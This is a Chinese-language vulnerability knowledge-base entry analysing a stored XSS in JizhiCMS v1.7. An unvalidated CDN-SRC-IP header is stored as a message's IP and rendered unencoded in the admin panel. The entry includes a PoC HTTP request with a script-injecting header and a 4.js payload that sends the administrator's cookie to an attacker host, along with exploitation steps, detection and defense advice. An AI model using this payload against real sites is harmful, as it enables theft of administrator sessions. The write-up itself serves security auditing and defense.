---
id: web-generic-xss-jizhicms-message-getip-cdn-src-ip-admin-stored-xss
title: 极致CMS 留言 IP 经 GetIP() 盲信 CDN-SRC-IP 头：恶意头原样入库，后台留言详情 input value 未编码触发存储型 XSS 窃取管理员 Cookie
type: scenario
domain: web
path: web/generic/xss
technique: jizhicms-message-getip-header-admin-stored-xss
tags:
- php
- cms
- jizhicms
- xss
- stored-xss
- admin-panel
- header-injection
- code-audit
cve: []
severity: high
confidence: high
affected_versions: 极致CMS v1.7（原文审计对象版本；未给出修复版本与影响区间）
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1006
  verified_at: '2026-11-22T04:00:41+08:00'
  notes: 已对照原文与关键图核对：GetIP 优先取 HTTP_CDN_SRC_IP 且不校验（图01 GET /WWW/test8.php 原样回显 img onerror 测试串、响应头 nginx/1.17.7 PHP/5.6.40）、MessageController 将 GetIP 结果写入留言 ip、A/t/tpl/message-details.html 的 input value 直接输出、CDN-SRC-IP 头提交留言成功（图02 提交成功回显）均一致。00-36 中我另读了 13/17/18/19/23/25/26/29/30/31/33/34/35/36，余 03-10/14-16/20-22/24/27-28/32 为 XSS 触发/过程截图，按策略性未读，结论由代码与 01/02 支撑。affected_versions 保留原文审计版本 v1.7（原文未给修复区间，正确）；无 sources/source_url/文章ID（http 仅 PoC 地址）；dedup top 为自身，front-title XSS 卡 source/sink 不同；dup-scan 无本篇 pair。未验证点：未复跑，窃取 Cookie 依赖后台 Cookie 非 HttpOnly。
url: /docs/web/generic/xss/web-generic-xss-jizhicms-message-getip-cdn-src-ip-admin-stored-xss/
draft: false
kb_aliases:
- 极致CMS CDN-SRC-IP XSS
- GetIP 头注入 XSS
- 留言 IP 存储型 XSS
- 打管理员 Cookie
- message-details.html XSS
---

## 一句话结论

极致CMS v1.7 的 `GetIP()` 在存在 `HTTP_CDN_SRC_IP` 时直接把它作为客户端 IP 返回，不做任何格式校验；前台留言提交时 `$w['ip'] = GetIP()` 原样入库，后台“留言详情”模板 `message-details.html` 又把 IP 直接输出到 `<input ... value="{$data['ip']}">`。攻击者提交留言时带上 `CDN-SRC-IP: "><script src=//vps/4.js></script>`，管理员在后台点开该留言编辑页时脚本在后台会话中执行，可窃取管理员 Cookie。

## 原理

- **不可信的 IP 来源**：`/FrPHP/common/Functions.php` 的 `GetIP()` 先取 `REMOTE_ADDR`，随后：
  ```php
  if(isset($_SERVER['HTTP_CDN_SRC_IP'])) { $ip = $_SERVER['HTTP_CDN_SRC_IP']; }
  elseif (HTTP_CLIENT_IP 且匹配 IPv4 正则) { ... }
  elseif (X-Forwarded-For 提取 IPv4) { ... }
  return $ip;
  ```
  第一分支对 `CDN-SRC-IP` 头没有任何 `preg_match`/`filter_var` 校验，而 `CDN-SRC-IP` 可由客户端任意设置（对应 `$_SERVER['HTTP_CDN_SRC_IP']`）。
- **入库链路**：`/Home/c/MessageController.php::index()` 中 `$w['ip'] = GetIP();`，随后 `M('message')->add($w)` 把 ip 存入留言表；`body/user/tel` 等字段虽然走了 `frparam(...,1)`（`htmlspecialchars`+`addslashes`），但 `ip` 完全绕过了这层过滤。
- **后台渲染 sink**：`/A/t/tpl/message-details.html` 约 86-94 行：
  ```html
  <input type="text" id="ip" value="{$data['ip']}" name="ip" autocomplete="off" class="layui-input">
  ```
  模板直接把 ip 填进双引号属性，没有 HTML 实体化；头值中的 `"` 可闭合 value 属性，`>` 闭合标签后注入 `<script>`，形成存储型 XSS。
- **触发方式**：留言 IP 不在留言列表直接展示，需要管理员点开“编辑/详情”查看该留言，属于“诱导管理员点开恶意留言”的存储型 XSS；脚本在后台域执行，可读取 `document.cookie`（非 HttpOnly）或以管理员身份发起请求。
- **为什么成立**：开发者把“CDN 回源头”当成可信网络层数据，但该头只是普通 HTTP 头；输入侧没有校验、输出侧没有编码，两个缺失叠加成跨权限 XSS。

## 触发条件

- 目标为极致CMS v1.7（或存在同款 `GetIP()` 先判 `HTTP_CDN_SRC_IP` 逻辑的版本）。
- 前台留言功能开启，攻击者可匿名/以普通会员提交留言（若需验证码则一并通过）。
- 管理员会在后台打开留言详情/编辑页查看 IP。
- 管理员会话 Cookie 非 HttpOnly，或后台无有效 CSP（决定能否直接窃取会话）。

## 利用步骤

1. 确认 `GetIP()` 逻辑：可在本地用同款函数 + `CDN-SRC-IP: <img src=x onerror=alert(1)>` 验证输出未过滤（原文图 01）。
2. 构造 payload，例如 `"><script src="http://<vps>/4.js"></script>`，`4.js` 内容 `new Image().src="http://<vps>:10006/cookies.php?cookie="+document.cookie;`。
3. 向 `/message/index.html` 提交正常留言，同时在请求头加入 `CDN-SRC-IP: <上述 payload>`（其他字段正常，过验证码）。
4. 留言入库后，等待/诱导管理员进入后台留言管理点开该条留言（“编辑”）。
5. 管理员浏览器在 `value` 属性处执行脚本，VPS 监听端口收到管理员 Cookie（原文图 02-04 演示了触发与外带）。

## PoC

```http
POST /message/index.html HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
CDN-SRC-IP: "><script src="http://attacker/4.js"></script>

tid=4&user=test&title=test&tel=13011111111&body=hello
```

```javascript
// 4.js
var image=new Image();
image.src="http://attacker:10006/cookies.php?cookie="+document.cookie;
```

说明：原文在本地环境用 `GET /WWW/test8.php` 直接 echo `GetIP()`，带 `CDN-SRC-IP: <img src=x onerror=alert(1)>1212121` 时响应原样输出（图 01）；留言触发与 Cookie 外带见原文图 02-04。未在真实目标复跑。

## 变体与关联

- 变体：同一 `CDN-SRC-IP` 头还进入留言 `ip` 字段的 SQL 语句，形成 INSERT 注入（见 [[web-generic-sqli-jizhicms-message-getip-cdn-src-ip-insert]]）；`X-Forwarded-For`/`Client-IP` 分支因有 IPv4 正则约束较难直接注入 HTML，但 `CDN-SRC-IP` 无校验。
- 关联：[[web-generic-xss-jizhicms-front-article-title-admin-layui-stored-xss]]（同 CMS 前台字段进后台 layui 渲染的另一处存储型 XSS）、[[web-generic-xss-jizhicms-error-msg-reflect]]（同 CMS 反射型）。
- 边界：留言 IP 不在列表页展示、管理员不点开编辑页时不触发；Cookie 为 HttpOnly 时需改为后台内操作；修复版本对头值做 IP 校验/输出编码后失效。

## 检测与防御

- 检测：请求头 `CDN-SRC-IP` 含 `<`、`>`、`"`、`'`、`script`、`onerror` 等非 IP 字符；留言表 `ip` 字段出现 HTML/JS 片段；后台打开留言详情时出现异常脚本/外带请求。
- 防御：`GetIP()` 用 `filter_var($ip, FILTER_VALIDATE_IP)` 校验并只接受 IP；优先只信任受控代理的固定头并校验来源；模板对所有输出做 `htmlspecialchars(..., ENT_QUOTES)`；会话 Cookie 设 HttpOnly/Secure/SameSite；后台加 CSP。
